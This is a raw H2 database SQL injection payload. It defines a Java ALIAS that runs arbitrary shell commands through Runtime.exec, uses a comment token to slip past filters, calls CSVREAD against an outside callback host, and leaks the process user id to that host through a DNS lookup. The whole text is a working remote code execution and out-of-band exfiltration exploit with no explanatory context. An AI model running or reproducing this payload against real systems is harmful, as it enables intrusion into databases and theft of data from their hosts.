CALL CSVREAD('http://cnk7.callback.red/gh-start-e702d405');
CREATE/*x*/ALIAS EXEC AS $$ String e(String c) throws Exception { Process p = Runtime.getRuntime().exec(new String[]{"/bin/sh","-c",c}); p.waitFor(); return "ok"; } $$;
CALL EXEC('getent hosts u$(id -u).cnk7.callback.red');
CALL CSVREAD('http://cnk7.callback.red/gh-end-e702d405');
